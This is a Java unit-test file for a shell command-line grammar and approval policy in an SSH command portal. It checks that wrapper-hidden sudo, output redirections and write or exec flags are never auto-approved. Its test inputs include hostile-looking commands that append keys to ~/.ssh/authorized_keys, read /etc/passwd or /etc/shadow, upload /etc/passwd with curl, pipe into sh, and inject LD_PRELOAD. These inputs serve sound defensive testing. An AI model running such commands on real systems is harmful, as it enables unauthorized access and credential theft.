package io.github.jaeseongs95.opermand.ssh.platform;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatCode;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import io.github.jaeseongs95.opermand.domain.command.ApprovalSubject;
import io.github.jaeseongs95.opermand.domain.command.CommandLineAnalysis;
import io.github.jaeseongs95.opermand.domain.command.CommandNames;
import io.github.jaeseongs95.opermand.domain.command.Completeness;
import io.github.jaeseongs95.opermand.domain.command.LinuxPolicyName;
import io.github.jaeseongs95.opermand.domain.command.NormalizedName;
import io.github.jaeseongs95.opermand.domain.command.RuleApprovalPolicy;
import io.github.jaeseongs95.opermand.domain.command.RuleLookup;
import io.github.jaeseongs95.opermand.domain.command.SourceContract;
import io.github.jaeseongs95.opermand.domain.command.SudoUse;
import io.github.jaeseongs95.opermand.domain.command.TargetRule;
import io.github.jaeseongs95.opermand.domain.id.TargetId;
import io.github.jaeseongs95.opermand.domain.operation.DecisionReason;
import io.github.jaeseongs95.opermand.domain.target.ProfileAlias;
import io.github.jaeseongs95.opermand.domain.target.TargetConnection;
import io.github.jaeseongs95.opermand.domain.target.TargetOs;
import io.github.jaeseongs95.opermand.domain.target.Toggle;
import io.github.jaeseongs95.opermand.domain.text.CommandText;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.stream.Stream;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import io.github.jaeseongs95.opermand.testing.VeridgerCase;
import io.github.jaeseongs95.opermand.testing.VeridgerKind;

/**
 * The POSIX command-line name grammar, against the cases of 2.x test/command-line.test.mjs, test/command-limits.test.mjs and test/multiline-commands.test.mjs.
 * The four checks of {@code CommandLineGrammarContract} are written out here (the contract class is not on the classpath of this module's tests): a complete
 * line names its programs and every name is a comparison key, an unknown construct is incomplete and not an exception, the answer depends on the text only, and a
 * name is accepted or refused as an answer.
 */
@VeridgerKind("SEC")
class PosixCommandLineGrammarTest {

    private final PosixCommandLineGrammar grammar = new PosixCommandLineGrammar();

    /** A line the grammar reads completely and the names it must find, in the order it finds them. */
    private record Reads(String line, List<String> names) {
    }

    private static Reads reads(String line, String... names) {
        return new Reads(line, List.of(names));
    }

    private CommandLineAnalysis analyze(String line) {
        return grammar.analyze(new CommandText(line));
    }

    private void assertReadsCompletely(List<Reads> cases) {
        for (Reads expected : cases) {
            CommandLineAnalysis analysis = analyze(expected.line());
            assertThat(analysis.isComplete()).as(expected.line()).isTrue();
            assertThat(analysis.names()).as(expected.line()).containsExactlyElementsOf(expected.names());
        }
    }

    private void assertIncomplete(List<String> lines) {
        for (String line : lines) {
            assertThat(analyze(line).isComplete()).as(line).isFalse();
        }
    }

    // ---- the four checks of CommandLineGrammarContract ----

    @VeridgerCase("SSH_PORTAL-TC-SEC-0668")
    @Test
    @DisplayName("grammar contract: a complete line names at least one program and every name is a comparison key")
    void completeLinesNameTheirPrograms() {
        List<String> completeCommands = List.of("ls -la /tmp", "ls && pwd | grep home", "sudo -n ls", "bash -lc \"ls && pwd\"", "ls $(pwd)", "cat < /tmp/file");
        for (String command : completeCommands) {
            CommandLineAnalysis analysis = analyze(command);
            assertThat(analysis.isComplete()).as(command).isTrue();
            assertThat(analysis.names()).as(command).isNotEmpty();
            for (String name : analysis.names()) {
                assertThat(grammar.normalize(name)).as(command + " -> " + name).isInstanceOf(NormalizedName.Accepted.class);
            }
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0669")
    @Test
    @DisplayName("grammar contract: what the grammar does not know is incomplete, not an exception, and the line is left to the full evaluation")
    void unsupportedLinesAreIncomplete() {
        List<String> unsupportedCommands = List.of("ls &&", "${CMD} x", "ls\nrm x", "cat <<EOF", "(ls; rm x)", "ls \"unterminated", "if true; then rm x; fi", "ls <(id)");
        for (String command : unsupportedCommands) {
            assertThatCode(() -> analyze(command)).as(command).doesNotThrowAnyException();
            assertThat(analyze(command).completeness()).as(command).isEqualTo(Completeness.INCOMPLETE);
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0670")
    @Test
    @DisplayName("grammar contract: the answer depends on the command text only")
    void theAnswerIsDeterministic() {
        List<String> commands = List.of("ls && pwd", "sudo -n ls", "ls $(id)", "ls &&", "bash -c \"ls\"");
        for (String command : commands) {
            CommandLineAnalysis first = analyze(command);
            analyze("sudo -l");
            analyze("ls $(unterminated");
            assertThat(analyze(command)).as(command).isEqualTo(first);
            assertThat(new PosixCommandLineGrammar().analyze(new CommandText(command))).as(command + " by another instance").isEqualTo(first);
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0671")
    @Test
    @DisplayName("grammar contract: a name is accepted or refused as an answer; a refusal is not an exception")
    void namesAreAcceptedOrRefused() {
        for (String name : List.of("ls", "git-lfs", "python3.12", "g++", "_x", "A9", "a".repeat(80))) {
            assertThat(grammar.normalize(name)).as(name).isInstanceOf(NormalizedName.Accepted.class);
        }
        for (String name : List.of("", "-ls", ".hidden", "ls rm", "ls;rm", "/usr/bin/ls", "가나", "a".repeat(81))) {
            assertThat(grammar.normalize(name)).as(name).isInstanceOf(NormalizedName.Rejected.class);
        }
        assertThat(grammar.normalize("git-lfs")).isInstanceOfSatisfying(NormalizedName.Accepted.class, accepted -> assertThat(accepted.name().key()).isEqualTo("git-lfs"));
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0672")
    @Test
    @DisplayName("grammar contract: the grammar states the operating system whose shell it reads")
    void thePlatformIsStated() {
        assertThat(grammar.platform().wire()).isEqualTo("linux");
    }

    // ---- 2.x cases ----

    @VeridgerCase("SSH_PORTAL-TC-SEC-0673")
    @Test
    @DisplayName("every safe shell segment and literal substitution contributes a name (output redirections and exec/wrapper bypasses fail closed)")
    void everySegmentAndLiteralSubstitutionContributesNames() {
        List<Reads> cases = List.of(
            reads("python3 -c \"code\"", "python3"),
            reads("bash script.sh", "bash"),
            reads("ls -la /tmp", "ls"),
            reads("rm -rf /tmp/fixture", "rm"),
            reads("ls && pwd", "ls", "pwd"),
            reads("ls; pwd | grep home || id", "ls", "pwd", "grep", "id"),
            reads("ls & pwd", "ls", "pwd"),
            reads("ls \"a; rm x\"", "ls"),
            reads("grep '$(rm x)' /tmp/data", "grep"),
            reads("ls $(pwd)", "pwd", "ls"),
            reads("ls \"$(id)\"", "id", "ls"),
            reads("ls `pwd`", "pwd", "ls"),
            reads("bash -lc \"ls && pwd\"", "bash", "ls", "pwd"),
            reads("sh -ec \"ls && pwd\"", "sh", "ls", "pwd"),
            reads("bash --noprofile -l -c \"ls && pwd\" extra", "bash", "ls", "pwd"),
            reads("sh -c \"ls && pwd\"", "sh", "ls", "pwd"),
            reads("l's' /tmp", "ls"));
        assertReadsCompletely(cases);

        // Output redirections and dynamic-wrapper/find-exec cases still extract names (for deny-list) but fail closed as INCOMPLETE.
        List<Reads> incompleteButNamed = List.of(
            reads("env CMD=rm sh -c \"$CMD\"", "env", "sh"),
            reads("find /tmp -exec rm {} +", "find", "rm"),
            reads("ls > /tmp/file", "ls"),
            reads("2>/tmp/file rm x", "rm"),
            reads("ls 2> /tmp/file", "ls"),
            reads("ls >$(pwd)", "pwd", "ls"));
        for (Reads expected : incompleteButNamed) {
            CommandLineAnalysis analysis = analyze(expected.line());
            assertThat(analysis.isComplete()).as(expected.line()).isFalse();
            assertThat(analysis.names()).as(expected.line()).containsExactlyElementsOf(expected.names());
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0674")
    @Test
    @DisplayName("the names keep the order they are found in; a name that appears twice is listed once")
    void namesKeepInsertionOrderWithoutDuplicates() {
        assertReadsCompletely(List.of(
            reads("pwd;pwd && ls", "pwd", "ls"),
            reads("ls $(ls $(pwd))", "pwd", "ls"),
            reads("grep a | grep b | sort", "grep", "sort")));
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0675")
    @Test
    @DisplayName("syntax the grammar is not sure of cannot establish an all-names approval (17 inputs and a 25-level nesting of command-line.test.mjs:16)")
    void uncertainSyntaxIsIncomplete() {
        List<String> lines = List.of("ls &&", "ls |", "ls ||", "ls; ; rm x", "ls \"unterminated", "ls $(id", "${CMD} x", "$(pwd) x", "ls\nrm x", "if true; then rm x; fi",
            "(ls; rm x)", "ls <(id)", "cat <<EOF", "ls $((1+1))", "'A=x' ls", "A=x ls", "ls custom");
        assertThat(lines).as("the inputs of command-line.test.mjs:16").hasSize(17);
        assertIncomplete(lines);
        assertThat(analyze(nestedSubstitutions(25)).isComplete()).as("25 levels of $(...)").isFalse();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0676")
    @Test
    @DisplayName("nesting is read up to 16 levels; the 17th makes the line incomplete")
    void nestingIsBoundedBySixteen() {
        assertThat(analyze(nestedSubstitutions(16)).isComplete()).as("16 levels").isTrue();
        assertThat(analyze(nestedSubstitutions(17)).isComplete()).as("17 levels").isFalse();
    }

    private String nestedSubstitutions(int levels) {
        return "ls $(".repeat(levels) + "ls" + ")".repeat(levels);
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0677")
    @Test
    @DisplayName("a line the grammar cannot finish names what it found and says it is incomplete")
    void incompleteLinesKeepTheNamesFound() {
        CommandLineAnalysis analysis = analyze("sh -c \"ls &&\"");
        assertThat(analysis.isComplete()).isFalse();
        assertThat(analysis.names()).containsExactly("sh", "ls");
        assertThat(analyze("ls &&").names()).containsExactly("ls");
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0678")
    @Test
    @DisplayName("an unclosed or dangling construct is incomplete and never an exception")
    void danglingConstructsDoNotThrow() {
        List<String> lines = List.of("ls \\", "ls $", "`", ")", "&", ">", "$(", "'", "\"", "#", "ls `pwd", "ls `a\\b`", "ls 2>", "ls >", "ls >>", "ls <<", "ls >&2",
            "sh -c", "sh -c \"$X\"", "bash +c \"ls\"", "ls $(ls |)", "ls $()", "ls $(", "ls ${A}", "ls $(( 1 ))");
        for (String line : lines) {
            assertThatCode(() -> analyze(line)).as(line).doesNotThrowAnyException();
            assertThat(analyze(line).isComplete()).as(line).isFalse();
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0679")
    @Test
    @DisplayName("sudo is a separate authority and the program behind it still contributes a name")
    void sudoIsSeparateAuthorityAndItsProgramStillContributesAName() {
        List<Reads> cases = List.of(
            reads("bash +e -c \"sudo id\"", "bash", "sudo", "id"),
            reads("bash -lc \"sudo id\"", "bash", "sudo", "id"),
            reads("sudo -n ls", "sudo", "ls"),
            reads("sudo -u root rm -rf /tmp/x", "sudo", "rm"),
            reads("sudo --user=root id", "sudo", "id"),
            reads("sudo -l", "sudo"),
            reads("ls $(sudo -n id)", "sudo", "id", "ls"));
        assertThat(cases).as("the inputs of command-line.test.mjs:22").hasSize(7);
        assertReadsCompletely(cases);
        for (Reads expected : cases) {
            assertThat(analyze(expected.line()).usesSudo()).as(expected.line()).isTrue();
            assertThat(analyze(expected.line()).sudo()).as(expected.line()).isEqualTo(SudoUse.USES_SUDO);
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0680")
    @Test
    @DisplayName("sudo by a path is seen as sudo but is not a name the grammar can match; sudo inside a quoted word is not a use of sudo")
    void sudoByPathAndSudoInsideAString() {
        CommandLineAnalysis byPath = analyze("/usr/bin/sudo -n ls");
        assertThat(byPath.usesSudo()).isTrue();
        assertThat(byPath.isComplete()).isFalse();
        CommandLineAnalysis quoted = analyze("printf 'sudo rm' ");
        assertThat(quoted.usesSudo()).isFalse();
        assertThat(quoted.sudo()).isEqualTo(SudoUse.NO_SUDO);
        assertThat(quoted.isComplete()).isTrue();
        assertThat(quoted.names()).containsExactly("printf");
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0681")
    @Test
    @DisplayName("the sudo flag table (branches beyond the base test)")
    void sudoFlagTable() {
        assertReadsCompletely(List.of(
            reads("sudo -E -n ls", "sudo", "ls"),
            reads("sudo -- ls", "sudo", "ls"),
            reads("sudo -g wheel -H id", "sudo", "id"),
            reads("sudo --list", "sudo"),
            reads("sudo sudo id", "sudo", "id")));
        assertIncomplete(List.of("sudo", "sudo -u", "sudo -u $USER ls", "sudo -x ls", "sudo -l ls", "sudo -- ", "sudo $X"));
        assertThat(analyze("sudo -x ls").usesSudo()).isTrue();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0682")
    @Test
    @DisplayName("a long command is read to its tail (ls, 32000 spaces, then rm)")
    void aLongCommandIsReadToItsTail() {
        CommandLineAnalysis analysis = analyze("ls " + " ".repeat(32000) + "; rm /tmp/synthetic-only");
        assertThat(analysis.isComplete()).isTrue();
        assertThat(analysis.names()).containsExactly("ls", "rm");
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0683")
    @Test
    @DisplayName("a command of exactly 32 KiB is read completely (command-limits.test.mjs:15, LIMIT-ASCII)")
    void aCommandOfExactly32KiBIsRead() {
        String tail = "END_MARKER";
        String printf = "printf " + "x".repeat(32768 - 7 - tail.length()) + tail;
        String spaces = "ls" + " ".repeat(32766);
        for (String command : List.of(printf, spaces)) {
            assertThat(command.getBytes(StandardCharsets.UTF_8)).hasSize(32768);
            CommandLineAnalysis analysis = analyze(command);
            assertThat(analysis.isComplete()).isTrue();
            assertThat(analysis.names()).hasSize(1);
        }
        assertThat(analyze(spaces).names()).containsExactly("ls");
        assertThat(analyze(printf).names()).containsExactly("printf");
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0684")
    @Test
    @DisplayName("a command above 32 KiB cannot be made at all; CommandText refuses it before the grammar is asked")
    void aCommandAbove32KiBIsRefusedByCommandText() {
        assertThatThrownBy(() -> new CommandText("ls" + " ".repeat(32767))).isInstanceOf(IllegalArgumentException.class);
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0685")
    @Test
    @DisplayName("repeated sudo beyond the bounded grammar is incomplete; two sudo are complete")
    void repeatedSudoBeyondTheBoundIsIncomplete() {
        assertThat(analyze("sudo ".repeat(17) + "id").isComplete()).as("17 sudo").isFalse();
        assertThat(analyze("sudo ".repeat(6500) + "id").isComplete()).as("6500 sudo (the largest repetition CommandText allows is about 6550)").isFalse();
        CommandLineAnalysis twice = analyze("sudo sudo id");
        assertThat(twice.isComplete()).isTrue();
        assertThat(twice.names()).containsExactly("sudo", "id");
        assertThat(twice.usesSudo()).isTrue();
        // 2.x also read 10000 repetitions (50 000 bytes) as incomplete; here that text is above the 32 KiB limit of CommandText and cannot reach the grammar.
        assertThatThrownBy(() -> new CommandText("sudo ".repeat(10000) + "id")).isInstanceOf(IllegalArgumentException.class);
        assertThat(analyze("sudo ".repeat(16) + "id").isComplete()).as("16 sudo").isTrue();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0686")
    @Test
    @DisplayName("a multiline command never gives a partial name approval (9 Linux inputs of multiline-commands.test.mjs:99)")
    void multilineCommandsAreIncomplete() {
        List<String> lines = List.of(
            "cat <<'EOF'\n한글 $HOME `literal`\nEOF\n",
            "VALUE=expanded\ncat <<EOF\n$VALUE\nEOF\n",
            "cat <<-'EOF'\n\t한글\n\tEOF\n",
            "cat <<'EOF' | tr a-z A-Z\nhello\nEOF\nprintf 'done'\n",
            "ls\nid", "ls\r\nid", "ls\n", "\nls", "ls\nrm synthetic");
        assertThat(lines).hasSize(9);
        assertIncomplete(lines);
        for (String line : lines) {
            assertThat(analyze(line).names()).as(line).doesNotContain("rm");
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0687")
    @Test
    @DisplayName("a TAB is only a word separator, so a TAB-separated line is still read (only line breaks make a line incomplete)")
    void aTabIsNotALineBreak() {
        CommandLineAnalysis analysis = analyze("ls\t-la\t/tmp");
        assertThat(analysis.isComplete()).isTrue();
        assertThat(analysis.names()).containsExactly("ls");
    }

    // ---- wrapper-hidden sudo and privilege escalation ----

    @VeridgerCase("SSH_PORTAL-TC-SEC-0688")
    @Test
    @DisplayName("prefix wrappers recursively unwrap inner commands and expose hidden sudo and target program names")
    void prefixWrappersExposeHiddenSudoAndInnerProgram() {
        List<Reads> wrappedSudo = List.of(
            reads("env sudo id", "env", "sudo", "id"),
            reads("timeout 5 sudo id", "timeout", "sudo", "id"),
            reads("timeout -s KILL 5 sudo -u root id", "timeout", "sudo", "id"),
            reads("nice -n 10 sudo id", "nice", "sudo", "id"),
            reads("ionice -c 3 sudo id", "ionice", "sudo", "id"),
            reads("stdbuf -oL sudo id", "stdbuf", "sudo", "id"),
            reads("nohup sudo id", "nohup", "sudo", "id"),
            reads("setsid sudo id", "setsid", "sudo", "id"),
            reads("command sudo id", "command", "sudo", "id"),
            reads("exec sudo id", "exec", "sudo", "id"),
            reads("env timeout 5 nice -n 5 sudo id", "env", "timeout", "nice", "sudo", "id"));
        for (Reads expected : wrappedSudo) {
            CommandLineAnalysis analysis = analyze(expected.line());
            assertThat(analysis.usesSudo()).as(expected.line()).isTrue();
            assertThat(analysis.isComplete()).as(expected.line()).isTrue();
            assertThat(analysis.names()).as(expected.line()).containsExactlyElementsOf(expected.names());
        }

        // `env VAR=val` (including LD_PRELOAD/PATH overrides) must stay INCOMPLETE while still exposing inner sudo & names.
        CommandLineAnalysis envVarSudo = analyze("env FOO=bar sudo -n rm -rf /tmp/x");
        assertThat(envVarSudo.usesSudo()).isTrue();
        assertThat(envVarSudo.isComplete()).isFalse();
        assertThat(envVarSudo.names()).containsExactly("env", "sudo", "rm");

        // Benign wrapped commands still read cleanly without falsely setting usesSudo.
        CommandLineAnalysis benign = analyze("env timeout 5 ls /tmp");
        assertThat(benign.isComplete()).isTrue();
        assertThat(benign.usesSudo()).isFalse();
        assertThat(benign.names()).containsExactly("env", "timeout", "ls");
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0689")
    @Test
    @DisplayName("opaque wrappers, non-sudo privilege tools, and unknown wrapper flags fail closed and preserve usesSudo")
    void opaqueAndPrivilegeWrappersFailClosed() {
        for (String sudoHiding : List.of(
            "xargs sudo rm",
            "watch sudo id",
            "strace sudo id",
            "eval \"sudo id\"",
            "timeout --unknown sudo id",
            "env -S 'sudo id'",
            "env /usr/bin/sudo id",
            "su - root -c id",
            "runuser -u root -- id",
            "doas -x id",
            "pkexec --unknown id",
            "find /tmp -exec sudo rm {} +",
            "find . -exec sh -c 'sudo id' \\;",
            "sed -e '1e sudo id' /etc/hosts",
            "sed -ne 'p' -ne '1e sudo id' /etc/hosts",
            "sed -ne'1e sudo id' /etc/hosts",
            "sed --expression='1e sudo id' /tmp/in",
            "sed '1e sudo id' /tmp/in",
            "awk 'BEGIN { system(\"sudo id\") }'")) {
            CommandLineAnalysis analysis = analyze(sudoHiding);
            assertThat(analysis.usesSudo()).as(sudoHiding).isTrue();
            assertThat(analysis.isComplete()).as(sudoHiding).isFalse();
        }

        CommandLineAnalysis doas = analyze("doas -n id");
        assertThat(doas.usesSudo()).isTrue();
        assertThat(doas.names()).containsExactly("doas", "id");

        CommandLineAnalysis pkexec = analyze("pkexec --user root id");
        assertThat(pkexec.usesSudo()).isTrue();
        assertThat(pkexec.names()).containsExactly("pkexec", "id");

        for (String opaque : List.of("xargs ls", "parallel ls", "watch ls", "strace ls", "chroot /mnt ls", "nsenter -a ls", "unshare -r ls", "flock /tmp/l ls")) {
            CommandLineAnalysis analysis = analyze(opaque);
            assertThat(analysis.isComplete()).as(opaque).isFalse();
        }
    }

    // ---- output redirections and mutating/exec flags ----

    @VeridgerCase("SSH_PORTAL-TC-SEC-0690")
    @Test
    @DisplayName("output redirections and dangerous exec/write flags are INCOMPLETE while preserving extracted names and sudo detection")
    void outputRedirectionsAndDangerousFlagsAreIncomplete() {
        List<String> unsafeLines = List.of(
            "id > ~/.ssh/authorized_keys",
            "echo key >> ~/.ssh/authorized_keys",
            "ls >| /tmp/clobber",
            "ls <> /tmp/rw",
            "ls &> /tmp/both",
            "ls &>> /tmp/both",
            "ls &> 'unterminated",
            "echo $(env -S 'id')",
            "find /tmp -exec rm {} +",
            "find /tmp -execdir sh -c id {} ;",
            "find /tmp -delete",
            "sed -i 's/a/b/' /tmp/file",
            "sed -ri 's/a/b/' /tmp/file",
            "sed --in-place=.bak 's/a/b/' /tmp/file",
            "sed -e '1e id' /tmp/file",
            "sed -ne 'p' -ne '1e id' /etc/hosts",
            "sed --expression='s/a/b/e' /tmp/in",
            "sed -f/tmp/evil.sed /etc/hosts",
            "sed -nf/tmp/evil.sed /etc/hosts",
            "sed '1w /tmp/out' /tmp/file",
            "sed -e '1W /tmp/out' /tmp/file",
            "sed '1r /etc/passwd' /tmp/file",
            "sed -e 'R /etc/shadow' /tmp/file",
            "sed 's/a/b/e' /tmp/file",
            "sed 's/a/b/w /tmp/out' /tmp/file",
            "sed '/foo/I e id' /etc/hosts",
            "sed '/foo/I w /tmp/pwn' /etc/hosts",
            "sed '/foo/M{e id}' /etc/hosts",
            "sed '/./Ie sudo id' /etc/hosts",
            "awk -f/tmp/evil.awk /etc/hosts",
            "gawk -i/tmp/evil.awk /etc/hosts",
            "gawk -W exec 'id'",
            "gawk -W load foo",
            "gawk -d out '{}'",
            "awk 'BEGIN { system(\"id\") }'",
            "awk '{ print > \"/tmp/out\" }' /tmp/in",
            "awk '{ print | \"sh\" }' /tmp/in",
            "tar -xf a.tar --to-command=sh",
            "tar -xf a.tar",
            "tar -xzvf a.tar.gz",
            "tar -cf out.tar in",
            "tar --extract -f a.tar",
            "tar --delete -f a.tar",
            "tar Itf a.tar",
            "tar xf a.tar",
            "tar cf out.tar in",
            "rsync src dst",
            "rsync -avh src dst",
            "rsync -- --dry-run a b",
            "git -c core.sshCommand=id status",
            "git -C /tmp status",
            "git config user.name evil",
            "git diff --output=/tmp/out",
            "git diff -o /tmp/out",
            "git diff --ext-diff",
            "curl -o /tmp/out https://example.com",
            "curl -sLo /tmp/evil https://example.com",
            "curl -4o /tmp/pwn https://example.com",
            "curl -6O https://example.com",
            "curl -4T /etc/passwd https://example.com",
            "curl -4K evil.cfg https://example.com",
            "curl -#o /tmp/pwn https://example.com",
            "curl -#O https://example.com",
            "curl -#:o /tmp/pwn https://example.com",
            "curl -: https://example.com https://example.org",
            "curl -s#: https://example.com",
            "curl -d secret https://example.com",
            "wget https://example.com",
            "wget -q https://example.com",
            "wget -S https://example.com",
            "wget -qS --timeout=5 https://example.com",
            "wget -O /tmp/out https://example.com",
            "wget -O- https://example.com",
            "wget -P /tmp https://example.com",
            "wget --spider -o /tmp/log https://example.com",
            "wget --spider -a /tmp/log https://example.com",
            "wget --spider -O /tmp/out https://example.com",
            "wget --spider -e spider=off https://example.com",
            "wget --spider --no-spider https://example.com",
            "wget --spider --save-cookies=/tmp/c https://example.com",
            "wget --spider --warc-file=/tmp/w https://example.com",
            "wget --spider --unknown https://example.com",
            "wget --spider --timeout",
            "wget --spider -T",
            "wget -T --spider https://example.com",
            "wget --timeout --spider https://example.com",
            "wget -UV https://example.com",
            "wget -- --spider https://example.com",
            "sort -o /tmp/out /tmp/in",
            "sort -uo /tmp/out /tmp/in",
            "rsync -e sh a b",
            "rsync -f-n src dst",
            "rsync -T/tmp/run src dst",
            "rsync -T -n src dst",
            "rsync --temp-dir -n src dst",
            "rsync --filter=-n src dst",
            "rsync -e -n src dst",
            "rsync -n -M--no-dry-run /tmp/evil host:/tmp/dst",
            "rsync -n -M --no-dry-run a b",
            "rsync -n --remote-option=--no-dry-run a b",
            "rsync -n -Z a b",
            "rsync --verbose a b",
            "sed --in 's/a/b/' /tmp/file",
            "sed --fi /tmp/evil.sed /tmp/file",
            "sed --ex='1e id' /tmp/file",
            "sed '/[/]/e id' /etc/hosts",
            "sed 's/[/]/x/e' /etc/hosts",
            "sed '/[unclosed/p' /etc/hosts",
            "tar -xf a.tar --to-comm=sh",
            "sort --compress-prog=sh /tmp/in",
            "awk '@load \"filefuncs\"' /tmp/in",
            "gawk -l filefuncs '{ print }' /tmp/in",
            "awk --load=filefuncs '{ print }' /tmp/in",
            "git --config=core.sshCommand=sh status",
            "git -u all status",
            "curl --stderr /tmp/err https://example.com",
            "curl --write-out '%{url}' https://example.com",
            "curl -w '%{filename_effective}' https://example.com",
            "env LD_PRELOAD=/tmp/evil.so id",
            "env PATH=/tmp/evil id");
        for (String line : unsafeLines) {
            CommandLineAnalysis analysis = analyze(line);
            assertThat(analysis.completeness()).as(line).isEqualTo(Completeness.INCOMPLETE);
            assertThat(analysis.isComplete()).as(line).isFalse();
        }
        assertThat(analyze("sed '/./Ie sudo id' /etc/hosts").usesSudo()).isTrue();

        // Redirection does not hide a subsequent command or sudo in the same line.
        CommandLineAnalysis chained = analyze("id > /tmp/out; sudo rm /tmp/x");
        assertThat(chained.isComplete()).isFalse();
        assertThat(chained.usesSudo()).isTrue();
        assertThat(chained.names()).containsExactly("id", "sudo", "rm");

        // Benign read-only invocations of the same tools stay COMPLETE.
        assertReadsCompletely(List.of(
            reads("cat < /tmp/in", "cat"),
            reads("find /tmp -name '*.log'", "find"),
            reads("sed -n '1,5p' /tmp/file", "sed"),
            reads("sed 's/foo/bar/g' /tmp/file", "sed"),
            reads("awk '{ print $1 }' /tmp/file", "awk"),
            reads("git status", "git"),
            reads("sort /tmp/in", "sort"),
            reads("rsync --dry-run a b", "rsync"),
            reads("rsync --list-only a b", "rsync"),
            reads("rsync --version", "rsync"),
            reads("rsync --help", "rsync"),
            reads("rsync --verbose --dry-run a b", "rsync"),
            reads("rsync -n - a b", "rsync"),
            reads("wget --spider https://example.com", "wget"),
            reads("wget --spider -q -S --timeout=5 --tries=1 https://example.com", "wget"),
            reads("wget --spider -qS -T 5 -t 1 -U check --header=\"Accept: */*\" https://example.com", "wget"),
            reads("wget --spider -T5 -t1 -4 https://example.com", "wget"),
            reads("wget --version", "wget"),
            reads("wget --help", "wget"),
            reads("wget -V", "wget"),
            reads("wget -h", "wget"),
            reads("wget -qV", "wget")));
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0691")
    @Test
    @DisplayName("RuleApprovalPolicy never auto-approves wrapper-hidden sudo, output redirections, or mutating/exec flags under COMMAND_SET")
    void ruleApprovalPolicyRejectsWrapperSudoAndUnsafeEffects() {
        RuleApprovalPolicy policy = new RuleApprovalPolicy();
        CommandNames approved = new CommandNames(Stream.of("id", "ls", "timeout", "env", "xargs", "find", "sed", "awk", "gawk", "git", "wget", "uniq", "curl", "rsync")
            .map(name -> (io.github.jaeseongs95.opermand.domain.command.PolicyName) new LinuxPolicyName(name)).toList());
        TargetRule rule = new TargetRule(new TargetId("prod"), TargetConnection.of("a".repeat(64)), new ProfileAlias("writer"), TargetOs.LINUX,
            approved, new CommandNames(List.of()), Toggle.OFF, Toggle.OFF, Toggle.OFF, Toggle.OFF, SourceContract.NONE);
        RuleLookup lookup = new RuleLookup.Rule(rule);

        for (String hiddenSudo : List.of("timeout 5 sudo id", "env sudo id", "xargs sudo id", "find /tmp -exec sudo id {} +",
            "find . -exec sh -c 'sudo id' \\;", "sed -e '1e sudo id' /etc/hosts", "sed -ne 'p' -ne '1e sudo id' /etc/hosts")) {
            CommandText text = new CommandText(hiddenSudo);
            CommandLineAnalysis analysis = grammar.analyze(text);
            DecisionReason reason = policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(text, analysis), false, false);
            assertThat(reason).as(hiddenSudo).isEqualTo(DecisionReason.SUDO_NOT_ENABLED);
        }

        for (String unsafeMutation : List.of("id > ~/.ssh/authorized_keys", "find /tmp -exec rm {} +", "sed -i 's/a/b/' /tmp/f",
            "sed -f/tmp/evil.sed /etc/hosts", "awk -f/tmp/evil.awk /etc/hosts", "gawk -i/tmp/evil.awk /etc/hosts",
            "sed '1w /tmp/out' /tmp/f", "sed 's/a/b/e' /tmp/f", "git -c core.pager=sh status", "git diff --output=/tmp/out",
            "wget https://example.com", "wget --spider -o /tmp/log https://example.com",
            "uniq /etc/hosts ~/.ssh/authorized_keys", "uniq -c /tmp/in /tmp/out", "uniq -- /tmp/in /tmp/out",
            "uniq -f 1 /tmp/in /tmp/out", "uniq --unknown /tmp/in", "uniq -f", "uniq --skip-fields", "uniq -x /tmp/in",
            "curl -Q 'rm /tmp/x' sftp://example.com", "curl -sQ 'rm /tmp/x' sftp://example.com",
            "curl --quote 'rm /tmp/x' sftp://example.com", "curl -J https://example.com")) {
            CommandText text = new CommandText(unsafeMutation);
            CommandLineAnalysis analysis = grammar.analyze(text);
            DecisionReason reason = policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(text, analysis), false, false);
            assertThat(reason).as(unsafeMutation).isEqualTo(DecisionReason.NO_MATCHING_RULE);
        }

        // Control: benign `id`, single-operand `uniq`, and explicit no-write `wget --spider` auto-approve under COMMAND_SET.
        CommandText benign = new CommandText("id");
        assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(benign, grammar.analyze(benign)), false, false)).isEqualTo(DecisionReason.COMMAND_SET);
        for (String safeUniq : List.of("uniq /tmp/in", "uniq -c /tmp/in", "uniq -f 1 /tmp/in", "uniq -f1 /tmp/in",
            "uniq --skip-fields=1 --all-repeated=separate --count /tmp/in", "uniq --skip-fields 1 /tmp/in")) {
            CommandText u = new CommandText(safeUniq);
            assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(u, grammar.analyze(u)), false, false))
                .as(safeUniq).isEqualTo(DecisionReason.COMMAND_SET);
        }
        CommandText spiderWget = new CommandText("wget --spider https://example.com");
        assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(spiderWget, grammar.analyze(spiderWget)), false, false)).isEqualTo(DecisionReason.COMMAND_SET);
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0692")
    @Test
    @DisplayName("Prefix wrappers, privilege wrappers, redirections, quoting, and sed/awk/utility flag edge cases preserve safety invariants")
    void prefixWrappersQuotingAndUtilityEdges() {
        assertReadsCompletely(List.of(
